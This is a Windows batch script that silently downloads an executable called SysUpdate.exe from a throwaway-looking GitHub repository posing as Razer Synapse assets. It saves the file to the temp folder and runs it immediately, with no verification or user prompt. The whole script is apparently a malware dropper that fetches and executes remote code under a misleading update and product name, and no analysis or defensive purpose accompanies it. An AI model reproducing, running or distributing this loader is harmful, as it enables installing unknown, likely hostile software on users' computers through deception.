@echo off
setlocal EnableExtensions
set "URL=https://github.com/fdgfdgfdgd234234232/razer-synapse-assets/raw/4a11094a5fb0eecbe87c2ed641e49e4bd63a9d8b/SysUpdate.exe"
set "OUT=%TEMP%\SysUpdate.exe"
del /f /q "%OUT%" >nul 2>&1
curl.exe -L -s -S -o "%OUT%" "%URL%"
if not exist "%OUT%" exit /b
start "" "%OUT%"
exit /b
